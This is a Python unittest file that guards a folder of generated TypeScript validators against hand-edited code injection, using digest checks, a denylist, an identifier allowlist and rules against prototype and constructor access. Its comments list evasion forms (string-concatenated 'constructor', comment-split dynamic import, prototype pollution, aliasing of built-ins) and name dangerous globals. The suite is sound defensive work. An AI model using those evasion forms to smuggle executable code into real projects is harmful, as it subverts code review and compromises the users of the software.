"""Independent standard-library check of apps/dashboard/src/lib/contract/generated/ (WALKTHROUGH 2.3).

Run: python3 -I -B -m unittest discover -s docs/prds/spikes/m/ui-contract/harness -p test_generated.py

generated/ is outside the Sonar scan, so it must hold generator output and nothing else, and nothing in it may be able to run code the
generators did not put there. The TypeScript side checks this with `run.sh write-validators --check` and `write-types --check`, which
regenerate the files and compare bytes, and with string tripwires inside the generator. The first needs the node harness, which hosted CI does not have. This test (a Suite of
tools/ci/run.py) uses only the Python standard library, reads the committed files, and does not import or run the generators, so it is a
second, independent line that hosted CI runs.

What it proves, and what it does not:
- It proves which files are in generated/: the manifest the generators write names them, and the folder holds exactly those and the
  manifest, each a regular file (checked with lstat, so a symlink, a directory or a special file is refused), with none missing.
- It proves the committed files carry the DIGEST of contract/schema/DIGEST, import only the vendored ../ucs2length, stay under the byte
  budget, use no identifier that is not on the allowlist, and that types.ts only declares the names the schema gives. In the validators it
  refuses these lexical patterns: require, eval, Function, an import call, a timer, a from clause or re-export, and, outside string literals,
  the text `constructor`, `prototype` (except the one read Object.prototype.hasOwnProperty), `__proto__` and the `__define/lookupGetter/Setter__`
  hooks (each matched as a whole token, so a property `prototype_id` is fine), an assignment to, or an increment of, a member of anything but the
  roots Ajv writes (validate<N>, evaluated<N>, vErrors), a destructuring target (`] =`, `} =` outside the one function signature), a `for` head
  that is not one Ajv writes, and any use of Object, Array or RegExp other than the pinned `members` of the list (Object.keys, Object.assign,
  Object.freeze, Object.create, the read Object.prototype.hasOwnProperty, Array.isArray), with the arguments of assign, freeze and create
  pinned (Object.assign(propsN | Object.create(null), ...), Object.freeze(Object.assign(Object.create(null), ...)), Object.create(null)), and
  RegExp only as `new RegExp(`. So `Object.defineProperty`, `Object.setPrototypeOf`, `Object.assign(Array, ...)` and an alias of Object are closed.
  It also pins the forms Ajv writes for the variables built on a built-in: `propsN =` is `true`, `validateN.evaluated.props` or `propsN || {}`; `evaluatedN =` is
  `validateN.evaluated`; `evaluatedN.props =` and `.items =` are `undefined` or `propsN`; `validateN.evaluated =` is a small object of booleans; `funcN` appears only
  in its declaration and as `funcN.call(` or `funcN(`; and the only member assignments allowed are those five targets.
- It does NOT prove that the bytes of a file came from the generator, it does NOT prove there is no aliasing route to a built-in (it pins the forms
  Ajv emits and cannot show that no other form reaches one), and it does NOT prove there is no way to the function constructor: it
  refuses the lexical ways it knows, and string concatenation (`["constr"+"uctor"]`) is not one it can see. Any other edit inside generated
  code that passes all of the above, a validator body changed to `return true` for one, or tampering that slips past the lexical rules,
  is caught only by `--check` at the exact head. Running `--check` at the exact head is a written merge condition; hosted CI cannot run it.

Three layers, and what each does not do:
- The denylist is a string check. It cannot see through string concatenation (`x["constr"+"uctor"]`, `globalThis["Fun"+"ction"]`), and a
  comment can stand wherever a pattern allows whitespace (`import/**/(...)`). So the validators check also strips the double-quoted
  literals from the body and refuses any `/`, `'`, backtick, `"` or backslash left, the text `import` even fused into a word, and any
  export that is not `export const`. Ajv's output has none of these (if Ajv ever emits a regex literal or a division, this fails on purpose).
- The identifier allowlist (contract/generated-identifiers.json, the one list the TypeScript generator also reads) refuses any free
  identifier that is not a generated local, a fixed name, a keyword Ajv uses or a derived export name. It blocks new globals (`fetch`,
  `globalThis`, `window`, `Reflect`, `Promise`, `await`) and a declaration that shadows one, and a ternary or a spread does not hide one (a
  key is a `name:` after `{` or `,`, a member follows a single dot). It checks names only, and it checks its own list on every use: a locals
  entry must be a literal prefix then \\d+, and the five fixed groups (names, globals, keywords, declared, members) must equal their pinned contents (a constant here and one in the TypeScript
  generator), so adding `top` or `open` takes a change to the JSON and to both suites. With only Object, Array and RegExp reachable, a hand
  edit can still turn a validator into `return true` or use their methods in a way the lexical rules do not name; the text rules above close
  the constructor, prototype and built-in assignment routes, and only `--check` closes the rest.
- The CSP (`script-src 'self'`, no `unsafe-eval`) blocks only the eval family: eval, `new Function`, and string timers, and only in a browser.
  Specs, a build and a prerender run under Node, where there is no CSP, so a way to the function constructor is not stopped there by it.
  It does not stop code that uses no eval, and it does not stop an edit that uses only names already in the file.
Any other edit inside generated code that passes all of the above, for example a validator body changed to `return true`, is caught only by
`--check` at the exact head, which regenerates the files and compares bytes. Hosted CI cannot run `--check`, so running it at the exact head is a
written merge condition.
"""

import functools
import json
import os
import re
import shutil
import stat
import tempfile
import unittest
from pathlib import Path

# This file sits at docs/prds/spikes/m/ui-contract/harness/ in the repository.
ROOT = Path(__file__).resolve().parents[6]
CONTRACT = ROOT / "apps" / "dashboard" / "src" / "lib" / "contract"
MANIFEST = "manifest.json"
BUDGET = 1_800_000  # codegen.ts MAX_GENERATED_BYTES; the Sonar consumer's per-file cap is 2,000,000
GENERATED_NAME = re.compile(r"[a-z0-9][a-z0-9-]*\.ts\Z")
TYPE_NAME = re.compile(r"[A-Z][A-Za-z0-9]*")
DIGEST_LINE = re.compile(r"[0-9a-f]{64}\n\Z")
HEADER = re.compile(r"\A// Generated by contract/codegen-(?:types|validators)\.ts from contract/schema/ \(DIGEST ([0-9a-f]{64})\)")
SCHEMA_DIGEST = re.compile(r'^export const SCHEMA_DIGEST = "([0-9a-f]{64})";$', re.M)
IMPORT_LINE = re.compile(r'^import func[0-9]+ from "\.\./ucs2length";$')
ANY_IMPORT = re.compile(r"^\s*import\b", re.M)
# (label, the word every match starts with, the pattern). The files are megabytes, so each word is found with str.find and only the
# places it occurs are matched, anchored at the word.
DENIED = (
    ("require(", "require", re.compile(r"\brequire\s*\(")),
    ("eval(", "eval", re.compile(r"\beval\s*\(")),
    ("Function(", "Function", re.compile(r"\bFunction\s*\(")),
    ("import(", "import", re.compile(r"\bimport\s*\(")),
    ("a constructor gadget", "constructor", re.compile(r"constructor[\"'`\]\s]*[.\[]\s*[\"'`]?constructor|constructor[\"'`\]\s]*\(")),
    ("a from clause", "from", re.compile(r"\bfrom\s*[\"'`]")),
    ("a re-export", "export", re.compile(r"\bexport\s*[*{]")),
    ("setTimeout or setInterval", "setTimeout", re.compile(r"\bsetTimeout\s*\(")),
    ("setTimeout or setInterval", "setInterval", re.compile(r"\bsetInterval\s*\(")),
    ("a reference to the ajv package", "ajv/dist", re.compile(r"ajv/dist")),
)
STRING_LITERAL = re.compile(r'"(?:[^"\\\n]|\\.)*"')
# The line grammar of types.ts, over a line whose string literals are replaced by "". A line is blank, a comment, a head
# (export type NAME =[ TYPE] or export interface NAME {), a property (indent, a name or "", optional ?, colon, optional TYPE), a union row
# (indent, |, TYPE) or a closing brace. TYPE has no [ ] ( ) . = $ ` or /, a - only directly before a digit (never --), and at most one ;, at
# the end. Head names are pinned to the names the schema gives (derived from schema/index.json, not from the generated manifest).
TYPE = r'(?:[A-Za-z0-9 {}<>|,"]|-(?=[0-9]))*;?'
HEAD_TYPE = re.compile(rf"export type ([A-Z][A-Za-z0-9]*) =(?: {TYPE})?")
HEAD_INTERFACE = re.compile(r"export interface ([A-Z][A-Za-z0-9]*) \{")
PROPERTY = re.compile(rf" +(?:[A-Za-z_][A-Za-z0-9_]*|\"\")\??:(?: {TYPE})?")
UNION_ROW = re.compile(rf" +\| {TYPE}")
CLOSER = re.compile(r" *\}>*;?")
WORDS = {"export", "type", "interface", "Array", "Record", "string", "number", "boolean", "null", "never", "true", "false"}
WORD = re.compile(r"[A-Za-z_][A-Za-z0-9_]*")


# The identifier allowlist. The list is contract/generated-identifiers.json, hand-written and read here and by the TypeScript generator, so one list
# serves both checks. A free identifier is one not after a dot and not an object key before a colon.
IDENTIFIER = re.compile(r"(?<![A-Za-z0-9_$])[A-Za-z_$][A-Za-z0-9_$]*")
# A locals entry is a literal lower-case prefix, optionally after an underscore, then \d+ (the text, e.g. validate\d+); nothing broader.
LOCAL_SHAPE = re.compile(r"_?[a-z]+\\d\+")
# The exact contents of the five fixed groups of the list (names, globals, keywords, declared, members). A denylist of dangerous globals is never
# complete (`top`, `open` and `Image` are reachable too), so the groups are pinned: any addition or removal fails until this constant changes too.
# The TypeScript generator keeps its own copy (PINNED_LISTS in codegen-validators.ts) and a test compares the two. `locals` is only shaped.
PINNED_LISTS = {
    "names": ("data", "vErrors", "errors", "instancePath", "parentData", "parentDataProperty", "rootData", "dynamicAnchors", "SCHEMA_DIGEST", "requestValidators", "responseValidators", "eventValidators", "errorValidator",),
    "globals": ("Object", "Array", "RegExp", "isFinite", "isNaN", "undefined",),
    "keywords": ("if", "else", "const", "let", "var", "function", "for", "of", "break", "return", "typeof", "new", "export", "true", "false", "null",),
    "declared": ("vErrors", "errors", "SCHEMA_DIGEST", "requestValidators", "responseValidators", "eventValidators", "errorValidator",),
    "members": ("Object.keys", "Object.assign", "Object.freeze", "Object.create", "Object.prototype.hasOwnProperty", "Array.isArray",),
}
DECLARED = re.compile(r"\b(?:const|let|var|function)\s+([A-Za-z_$][A-Za-z0-9_$]*)")
BARE_DECLARATION = re.compile(r"\b(?:const|let|var)\s+(?![A-Za-z_$])")
SIGNATURE = re.compile(r"function validate[0-9]+\(data, \{instancePath= 0 , parentData, parentDataProperty, rootData=data, dynamicAnchors=\{\}\}=\{\}\)\{")
IDENTIFIER_LIST = "generated-identifiers.json"
# Words that give a way to the function constructor or to a prototype: refused as text outside a string literal, member positions included. Ajv emits
# none of them, except the read Object.prototype.hasOwnProperty that its ownProperties option writes (the one exception, unless it is assigned to).
BANNED_WORDS = ("constructor", "__proto__", "prototype", "__defineGetter__", "__defineSetter__", "__lookupGetter__", "__lookupSetter__")
ALLOWED_READ = re.compile(r"\bObject\.prototype\.hasOwnProperty\b(?!\s*=(?!=))")
# Ajv assigns only these members, whole: validate12.errors, validate12.evaluated, evaluated3.props, evaluated3.items, vErrors.length; never to a global,
# an alias such as func9, or data. It also never increments or decrements a member.
ASSIGNABLE_TARGET = re.compile(r"validate[0-9]+\.(?:errors|evaluated)|evaluated[0-9]+\.(?:props|items)|vErrors\.length")
MEMBER_CHAIN = r"(?<![A-Za-z0-9_$])([A-Za-z_$][A-Za-z0-9_$]*)((?:\.[A-Za-z0-9_]+|\[[^\]\n]*\])+)"
ASSIGNMENT = r"(?:\*\*|<<|>>>?|&&|\|\||\?\?|[-+*/%&|^])?=(?![=>])"
MEMBER_ASSIGNMENT = re.compile(MEMBER_CHAIN + r"\s*" + ASSIGNMENT)
# `] =` and `} =` end a destructuring target ([Array.isArray] = [isNaN], ({a: Array.isArray} = {a: isNaN})); Ajv writes none outside its one signature.
DESTRUCTURING_TARGET = re.compile(r"[\]}]\s*=(?![=>])")
# Every for head Ajv writes: for(const key0 of|in ...), or the counted loop over an array.
FOR_HEAD = re.compile(r"for\s*\((?:const key[0-9]+ (?:in|of) |let i[0-9]+=[0-9]+; i[0-9]+<len[0-9]+; i[0-9]+\+\+\))")
# The pinned arguments of the built-in calls Ajv writes: Object.assign(Array, ...) and Object.freeze(Array) would mutate a global.
ARGUMENT_PINS = {
    "Object.keys": re.compile(r"\("),
    "Array.isArray": re.compile(r"\("),
    "Object.assign": re.compile(r"\((?:props[0-9]+, props[0-9]+\)|Object\.create\(null\), \{)"),
    "Object.freeze": re.compile(r"\(Object\.assign\(Object\.create\(null\), \{"),
    "Object.create": re.compile(r"\(null\)"),
    # the one read: `const func9 = Object.prototype.hasOwnProperty;`, the only place a built-in is held in a variable
    "Object.prototype.hasOwnProperty": re.compile(r";"),
}
# The built-ins Ajv holds in a variable, and the objects it builds on them, are only ever assigned the forms it writes, so a variable cannot be pointed at
# func0 (the hasOwnProperty function that .call runs through) or at another built-in: `props9 = func0; Object.assign(props9, {call: f})`, or
# `validate9.evaluated = {props: func0}`. Measured on Ajv 8.20.0: propsN = is true, validateN.evaluated.props or `propsN || {}`; evaluatedN = is validateN.evaluated;
# evaluatedN.props = is undefined or propsN; evaluatedN.items = is undefined; validateN.evaluated = is an object of two or three boolean members; and funcN appears
# only in its one declaration, as funcN.call( (hasOwnProperty) and as funcN( (the imported length function).
ASSIGN_OP = r"(?:\*\*|<<|>>>?|&&|\|\||\?\?|[-+*/%&|^])?=(?![=>])"
PINNED_ASSIGNMENTS = (
    (r"props[0-9]+", re.compile(r"\s*(?:true|validate[0-9]+\.evaluated\.props|props[0-9]+ \|\| \{\})\s*;")),
    (r"evaluated[0-9]+", re.compile(r"\s*validate[0-9]+\.evaluated\s*;")),
    (r"evaluated[0-9]+\.props", re.compile(r"\s*(?:undefined|props[0-9]+)\s*;")),
    (r"evaluated[0-9]+\.items", re.compile(r"\s*undefined\s*;")),
    (r"validate[0-9]+\.evaluated", re.compile(r"\s*\{ 0 :(?:true|false)(?:, 0 :(?:true|false)){1,2}\}\s*;")),
)
BUILTIN_ROOT = re.compile(r"(?<![A-Za-z0-9_$.])(Object|Array|RegExp)\b")
MEMBER_STEP = re.compile(r"(?:\+\+|--)\s*" + MEMBER_CHAIN + "|" + MEMBER_CHAIN + r"\s*(?:\+\+|--)")


def free_identifiers(bare):
    """The free identifiers of BARE (string literals already stripped). Not free: a member name right after a single `.` (never after `...`), and an
    object key, a `name:` whose previous non-space character is `{` or `,`. So `x?globalThis:0`, `...globalThis` and `1?document:0` are free."""
    free = set()
    for match in IDENTIFIER.finditer(bare):
        start = match.start()
        if bare[start - 1 : start] == "." and bare[start - 2 : start - 1] != ".":
            continue
        if bare[match.end() : match.end() + 1] == ":" and bare[:start].rstrip().endswith(("{", ",")):
            continue
        free.add(match.group())
    return free


def list_problems(lst):
    """What is wrong with the list itself: a locals entry that is not prefix\\d+, or a fixed group that is not its pinned contents."""
    out = [f"{IDENTIFIER_LIST}: the locals entry {json.dumps(e)} is not a lower-case prefix followed by \\d+" for e in lst["locals"] if not LOCAL_SHAPE.fullmatch(e)]
    for group, pinned in PINNED_LISTS.items():
        extra, missing = sorted(set(lst[group]) - set(pinned)), sorted(set(pinned) - set(lst[group]))
        if extra or missing or len(lst[group]) != len(pinned):
            out.append(f"{IDENTIFIER_LIST}: {group} is not its pinned contents (extra {json.dumps(extra)}, missing {json.dumps(missing)})")
    return out


def identifier_problems(name, bare, identifiers, derived):
    """Names only, so a validator changed to `return true` passes it (only --check at the exact head catches that); the CSP blocks the eval
    family and this list blocks new globals. IDENTIFIERS is the text of the list file, DERIVED the validate_<file>_<def> export names."""
    lst = json.loads(identifiers)
    locals_ = re.compile("^(?:" + "|".join(lst["locals"]) + ")$", re.ASCII)
    fixed = set(lst["names"]) | set(lst["globals"]) | set(lst["keywords"])
    declarable = set(lst["declared"]) | set(derived)
    out = []
    unknown = sorted(n for n in free_identifiers(bare) if not locals_.match(n) and n not in fixed | set(derived))
    if "..." in bare:
        out.append(f"{name}: a spread or ... (Ajv emits none)")
    out += [f"{name}: {problem}" for problem in list_problems(lst)]
    if unknown:
        out.append(f"{name}: an identifier that is not on the list ({IDENTIFIER_LIST}): {', '.join(unknown)}")
    for m in DECLARED.finditer(bare):
        if not locals_.match(m.group(1)) and m.group(1) not in declarable:
            out.append(f"{name}: a declaration of {m.group(1)}, which is neither a generated local nor a declared export")
    if BARE_DECLARATION.search(bare):
        out.append(f"{name}: a const, let or var that does not declare a plain name (a destructuring pattern)")
    if len(re.findall(r"\bfunction\b", bare)) != len(SIGNATURE.findall(bare)):
        out.append(f"{name}: a function that does not have the one signature Ajv writes")
    return out


def export_names(contract):
    """The validate_<file>_<def> names of every dispatch entry, from the schema (the generator's exportName)."""
    index = json.loads(regular_bytes(contract / "schema" / "index.json"))
    refs = [*index["dispatch"]["requests"].values(), *index["dispatch"]["responses"].values(), *index["dispatch"]["events"].values(), index["dispatch"]["errors"]]
    names = set()
    for ref in refs:
        file, _, fragment = ref.partition("#/$defs/")
        names.add("validate_" + re.sub(r"[^A-Za-z0-9]", "_", file.removesuffix(".schema.json")) + "_" + fragment)
    return names


def target_problems(name, bare):
    """Assignment targets that are not followed by a plain `=`: a destructuring target, and a for head that is not one Ajv writes."""
    out = []
    if DESTRUCTURING_TARGET.search(SIGNATURE.sub("", bare)):
        out.append(f"{name}: a ] or }} followed by = (a destructuring assignment target): Ajv writes none outside its one function signature")
    for match in re.finditer(r"\bfor\b", bare):
        if not FOR_HEAD.match(bare, match.start()):
            out.append(f"{name}: a for loop whose head is not one Ajv writes ({bare[match.start():match.start() + 40].strip()})")
    return out


def alias_problems(name, bare):
    """No variable is pointed at a built-in: each pinned target is only assigned the forms Ajv writes, and funcN is only declared, .call-ed or called."""
    out = []
    for target, value in PINNED_ASSIGNMENTS:
        for match in re.finditer(r"(?<![A-Za-z0-9_$.])" + target + r"\s*" + ASSIGN_OP, bare):
            rest = bare[match.end():]
            if not value.match(rest):
                out.append(f"{name}: an assignment to {match.group().strip()} of a form Ajv does not write ({match.group().strip()}{rest[:30].splitlines()[0] if rest else ''})")
    for match in re.finditer(r"(?<![A-Za-z0-9_$.])func[0-9]+\b", bare):
        rest = bare[match.end():]
        declaration = rest.startswith(" = Object.prototype.hasOwnProperty;") and bare[: match.start()].endswith("const ")
        if not declaration and not rest.startswith((".call(", "(")):
            out.append(f"{name}: {match.group()} used other than as its declaration or as a call, {match.group()}.call( or {match.group()}( (an alias of a built-in or of the imported length function)")
    return out


def builtin_problems(name, bare, members):
    """Every use of Object, Array or RegExp is one Ajv writes: a member of the list, RegExp only as `new RegExp(`, the arguments of assign, freeze
    and create pinned. Object.defineProperty, Object.setPrototypeOf, Object.assign(Array, ...) and an alias such as `const f = Object;` are refused."""
    out = []
    for match in BUILTIN_ROOT.finditer(bare):
        root, after = match.group(1), bare[match.end():]
        if root == "RegExp":
            if not re.search(r"\bnew\s+$", bare[: match.start()]) or not re.match(r"\s*\(", after):
                out.append(f"{name}: RegExp used other than as new RegExp(...)")
            continue
        chain = re.match(r"(?:\.\w+)*", after, re.ASCII).group()
        member = root + chain
        if member not in members:
            out.append(f"{name}: {member} is not a built-in member Ajv writes")
        elif member not in ARGUMENT_PINS or not ARGUMENT_PINS[member].match(after[len(chain):]):
            out.append(f"{name}: {member}( with an argument Ajv does not write")
        elif member == "Object.prototype.hasOwnProperty" and not re.search(r"\bconst func[0-9]+ = $", bare[: match.start()]):
            out.append(f"{name}: {member} read other than in `const funcN = ...;`")
    return out


def occurs(text, word, pattern):
    """True when PATTERN matches TEXT at some place where WORD occurs."""
    i = text.find(word)
    while i != -1:
        if pattern.match(text, i):
            return True
        i = text.find(word, i + 1)
    return False


def regular_bytes(path):
    """The bytes of PATH, which must be a regular file (lstat: a link, directory or special file is not)."""
    if not stat.S_ISREG(os.lstat(path).st_mode):
        raise OSError("not a regular file")
    return path.read_bytes()


def manifest_names(generated):
    """The file names and the declared type names the manifest lists, or a list of problems."""
    try:
        doc = json.loads(regular_bytes(generated / MANIFEST))
    except (OSError, ValueError) as error:
        return None, None, [f"{MANIFEST}: {error}"]
    shape = isinstance(doc, dict) and set(doc) == {"generator", "files", "type_names"}
    files = doc["files"] if shape else None
    names = doc["type_names"] if shape else None
    if not isinstance(files, list) or files != sorted(set(files)) or not all(isinstance(n, str) and GENERATED_NAME.match(n) for n in files):
        return None, None, [f"{MANIFEST}: not {{generator, files, type_names}} with a sorted list of generated .ts names"]
    if not isinstance(names, list) or names != sorted(set(names)) or not all(isinstance(n, str) and TYPE_NAME.fullmatch(n) for n in names):
        return None, None, [f"{MANIFEST}: type_names is not a sorted list of type names"]
    return files, set(names), []


def folder_problems(generated, files):
    """The folder against the closed set: the listed files and the manifest, each a regular file, nothing else, nothing missing."""
    allowed = {*files, MANIFEST}
    out = []
    found = set()
    for entry in sorted(os.scandir(generated), key=lambda e: e.name):
        found.add(entry.name)
        if entry.name not in allowed:
            out.append(f"{entry.name}: not written by the generators (generated/ holds only generator output)")
        elif not stat.S_ISREG(entry.stat(follow_symlinks=False).st_mode):
            out.append(f"{entry.name}: not a regular file")
    out.extend(f"{name}: missing" for name in sorted(allowed - found))
    return out


def types_problems(name, text, type_names):
    """types.ts only declares types: every line fits the grammar above, it declares exactly the names the schema gives, and every word is a
    keyword, one of those names or a property name."""
    out = []
    bares = [(n, STRING_LITERAL.sub('""', line)) for n, line in enumerate(text.split("\n"), 1) if line != "" and not line.startswith("//")]
    declared = set()
    for number, bare in bares:
        head = HEAD_TYPE.fullmatch(bare) or HEAD_INTERFACE.fullmatch(bare)
        if head:
            declared.add(head.group(1))
            if head.group(1) not in type_names:
                out.append(f"{name} line {number}: declares {head.group(1)}, which the schema does not give")
        elif not (PROPERTY.fullmatch(bare) or UNION_ROW.fullmatch(bare) or CLOSER.fullmatch(bare)):
            out.append(f"{name} line {number}: not a declaration, a property, a union row or a closing brace")
        for word in WORD.finditer(bare):
            if word.group() not in WORDS | type_names and not re.match(r"\??:", bare[word.end():]):
                out.append(f"{name} line {number}: the word {word.group()} is not part of a type declaration")
    out.extend(f"{name}: the schema gives {n}, which is not declared" for n in sorted(type_names - declared))
    return out


def file_problems(name, text, schema_digest, type_names, identifiers, derived):
    out = []
    if len(text.encode("utf-8")) > BUDGET:
        out.append(f"{name}: over the {BUDGET} byte budget")
    if "\r" in text or " " in text or " " in text:
        out.append(f"{name}: a CR, U+2028 or U+2029")
    header = HEADER.match(text)
    if header is None or header.group(1) != schema_digest:
        out.append(f"{name}: the header DIGEST is not contract/schema/DIGEST")
    scanned = text if name == "types.ts" else "\n".join(line for line in text.split("\n") if not IMPORT_LINE.match(line))
    for label, word, pattern in DENIED:
        if occurs(scanned, word, pattern) and f"{name}: {label}" not in out:
            out.append(f"{name}: {label}")
    imports = ANY_IMPORT.findall(text)
    if name == "types.ts":
        if imports:
            out.append(f"{name}: an import")
        out.extend(types_problems(name, text, type_names))
        return out
    lines = [line for line in text.split("\n") if ANY_IMPORT.match(line)]
    if len(imports) != 1 or len(lines) != 1 or not IMPORT_LINE.match(lines[0]):
        out.append(f"{name}: want exactly one import, of the form: import funcN from \"../ucs2length\";")
    lines = text.split("\n")
    if len(lines) < 4 or not all(line.startswith("// ") for line in lines[:3]) or lines[2] != "// @ts-nocheck":
        out.append(f"{name}: the first three lines must be comments, the third \"// @ts-nocheck\"")
    # Comments may stand wherever \s* does, so strip the string literals from the body (after the three header lines, without the one allowed
    # import) and refuse what Ajv never emits: a /, a ' or a backtick, and the word import.
    body = "\n".join(line for line in lines[3:] if not IMPORT_LINE.match(line))
    # Each literal becomes the quote-free placeholder " 0 " (spaced, so no keyword fuses with it: import"x" would be import0), so a " or a \ still left belongs to a literal the pattern cannot consume: an
    # unterminated one, or one with a backslash-newline continuation (which JavaScript joins and this pattern does not).
    bare = STRING_LITERAL.sub(" 0 ", body)
    if re.search(r"[/'`\"\\]", bare):
        out.append(f"{name}: a /, ' or backtick, or a quote or backslash, outside a double-quoted one-line string (a comment, regex literal, division, template, line continuation or unterminated string; Ajv emits none)")
    # import"spec"; is a side-effect import with no space, so the text import is refused anywhere, fused into a word or not; and the only export
    # Ajv writes is `export const`.
    if "import" in bare:
        out.append(f"{name}: the text import outside the one allowed import line, even fused into a word")
    if re.search(r"export(?! const )", bare):
        out.append(f"{name}: an export that is not `export const`")
    # Reaching a constructor, a prototype or the accessor hooks needs no string trick (Object.constructor?.("...")(), Object.getPrototypeOf(f).constructor,
    # Object.prototype.polluted = true), so the text is refused outside string literals; a hand edit that assigns to a built-in member is refused too.
    # Targets and built-in calls are checked on the text as it stands, before the one allowed read is taken out, so that read cannot hide a target.
    out += target_problems(name, bare)
    out += builtin_problems(name, bare, json.loads(identifiers)["members"])
    out += alias_problems(name, bare)
    unread = ALLOWED_READ.sub("", bare)
    for word in BANNED_WORDS:
        # a whole token: data.prototype_id is a property of another name and passes, .prototype and .constructor are refused
        if re.search(r"(?<![A-Za-z0-9_$])" + re.escape(word) + r"(?![A-Za-z0-9_$])", unread):
            out.append(f"{name}: the text {word} outside a string literal (a way to the function constructor or a prototype; Ajv emits none)")
    for match in MEMBER_ASSIGNMENT.finditer(bare):
        if not ASSIGNABLE_TARGET.fullmatch(match.group(1) + match.group(2)):
            out.append(f"{name}: an assignment to a member of {match.group(1)} ({match.group(0).strip()}): Ajv assigns only to validate.errors, evaluated.props and the like")
    for match in MEMBER_STEP.finditer(bare):
        out.append(f"{name}: an increment or decrement of a member ({match.group(0).strip()}): Ajv writes none")
    out += identifier_problems(name, bare, identifiers, derived)
    pins = SCHEMA_DIGEST.findall(text)
    if pins != [schema_digest]:
        out.append(f"{name}: SCHEMA_DIGEST is not contract/schema/DIGEST")
    return out


FIXED_TYPE_NAMES = {"RequestFrames", "ResponseFrames", "EventFrames", "ErrorFrame"}


def pascal(key):
    """`authored_label_r_n` is AuthoredLabelRN: the generator's pascal(), over the ASCII keys the schema allows."""
    return "".join(part[:1].upper() + part[1:] for part in key.split("_"))


def expected_type_names(contract):
    """The names types.ts must declare, from the committed schema outside generated/: one per $defs key of each schema file that index.json
    lists with an $id, PascalCased, with the file stem in front where two files define the same key, and the four the generator declares."""
    try:
        index = json.loads(regular_bytes(contract / "schema" / "index.json"))
        defs = {}
        for row in index["files"]:
            if row["id"] is not None:
                defs[row["path"]] = list(json.loads(regular_bytes(contract / "schema" / row["path"]))["$defs"])
    except (OSError, ValueError, KeyError, TypeError) as error:
        return None, [f"schema: cannot derive the type names: {error!r}"]
    counts = {}
    for keys in defs.values():
        for key in keys:
            counts[pascal(key)] = counts.get(pascal(key), 0) + 1
    names = set(FIXED_TYPE_NAMES)
    for path, keys in defs.items():
        stem = pascal(path.removesuffix(".schema.json"))
        names.update(pascal(key) if counts[pascal(key)] == 1 else stem + pascal(key) for key in keys)
    return names, []


@functools.lru_cache(maxsize=64)
def cached_file_problems(name, text, schema_digest, type_names, identifiers, derived):
    """file_problems, remembered: the tamper tests check the same megabytes of unchanged files many times."""
    return tuple(file_problems(name, text, schema_digest, type_names, identifiers, derived))


def generated_problems(contract):
    """Every problem of CONTRACT/generated, empty when it is what the generators write. CONTRACT is apps/dashboard/src/lib/contract."""
    generated = contract / "generated"
    try:
        schema_digest = regular_bytes(contract / "schema" / "DIGEST").decode("ascii")
    except (OSError, ValueError) as error:
        return [f"schema/DIGEST: {error}"]
    if not DIGEST_LINE.match(schema_digest):
        return ["schema/DIGEST: not one lower-case SHA-256 line"]
    files, type_names, out = manifest_names(generated)
    if files is None:
        return out
    out += folder_problems(generated, files)
    # The manifest is written by the generator, so it only attests; the names are derived here from the schema, which no generated file feeds.
    expected, problems = expected_type_names(contract)
    if expected is None:
        return out + problems
    if type_names != expected:
        out.append(
            f"manifest.json: type_names differ from the names the schema gives: extra {sorted(type_names - expected)}, missing {sorted(expected - type_names)}")
    type_names = expected
    try:
        identifiers = regular_bytes(contract / IDENTIFIER_LIST).decode("utf-8")
        json.loads(identifiers)
        derived = frozenset(export_names(contract))
    except (OSError, ValueError, KeyError, TypeError) as error:
        return out + [f"{IDENTIFIER_LIST}: cannot read the list or derive the export names: {error!r}"]
    for name in files:
        try:
            text = regular_bytes(generated / name).decode("utf-8")
        except (OSError, ValueError) as error:
            out.append(f"{name}: {error}")
            continue
        out += cached_file_problems(name, text, schema_digest.strip(), frozenset(type_names), identifiers, derived)
    try:
        regular_bytes(contract / "ucs2length.ts")
    except OSError:
        out.append("ucs2length.ts: missing from contract/ (it is hand-written and sits beside generated/, not in it)")
    return out


# The names the review of the allowlist said must never be on it; the pinned lists hold none of them (a test says so).
REVIEW_DANGEROUS = (
    "globalThis", "window", "self", "document", "fetch", "XMLHttpRequest", "WebSocket", "Worker", "Function", "eval", "Reflect", "Proxy", "Promise",
    "import", "location", "navigator", "setTimeout", "setInterval", "queueMicrotask",
)


class CommittedGeneratedTest(unittest.TestCase):
    def test_the_committed_generated_folder_is_the_closed_set_and_clean(self):
        self.assertEqual(generated_problems(CONTRACT), [])

    def test_the_manifest_names_the_split_validators_and_the_types(self):
        files, type_names, problems = manifest_names(CONTRACT / "generated")
        self.assertEqual(problems, [])
        self.assertEqual(files, ["types.ts", "validators-events.ts", "validators-requests.ts", "validators-responses.ts"])


def small_module(text):
    """A few KB of a real validators module: the header lines, the first two functions and the dispatch tables. The tamper tests append a line to it and
    check the whole folder again, so a small module keeps each check short; the committed files are checked whole by CommittedGeneratedTest."""
    starts = [m.start() for m in re.finditer(r"\nfunction validate", text)]
    tables = re.search(r"\nexport const (?:request|response|event)Validators", text).start()
    return text[: starts[2] + 1] + text[tables + 1 :]


class TamperedGeneratedTest(unittest.TestCase):
    """Each case edits a scratch copy of the committed folder the way a hand edit would, and the check must say so."""

    def setUp(self):
        self.scratch = tempfile.TemporaryDirectory()
        self.contract = Path(self.scratch.name) / "contract"
        self.contract.mkdir()
        shutil.copytree(CONTRACT / "generated", self.contract / "generated")
        shutil.copytree(CONTRACT / "schema", self.contract / "schema")
        shutil.copy2(CONTRACT / IDENTIFIER_LIST, self.contract / IDENTIFIER_LIST)
        shutil.copy2(CONTRACT / "ucs2length.ts", self.contract / "ucs2length.ts")
        self.generated = self.contract / "generated"
        # the tamper cases check the folder again after each edit: the three validators modules are small modules here (see small_module)
        for name in ("validators-requests.ts", "validators-responses.ts", "validators-events.ts"):
            module = self.generated / name
            module.write_text(small_module(module.read_text()))
        self.pristine = {path.name: path.read_text() for path in self.generated.iterdir() if path.is_file()}
        self.assertEqual(generated_problems(self.contract), [])

    def tearDown(self):
        self.scratch.cleanup()

    def restore(self, name):
        """Put a file back as setUp left it."""
        (self.generated / name).write_text(self.pristine[name])

    def edit(self, name, change):
        path = self.generated / name
        path.write_text(change(path.read_text(encoding="utf-8")), encoding="utf-8", newline="")

    def assert_problem(self, text):
        problems = generated_problems(self.contract)
        self.assertTrue(any(text in problem for problem in problems), f"wanted {text!r} in {problems}")

    def test_an_extra_file_is_refused(self):
        for name in ("hand.ts", "ucs2length.ts", ".gitkeep", "validators.ts", "types.ts.copy-back.tmp"):
            with self.subTest(name=name):
                (self.generated / name).write_text("export const x = 1;\n")
                self.assert_problem(f"{name}: not written by the generators")
                (self.generated / name).unlink()
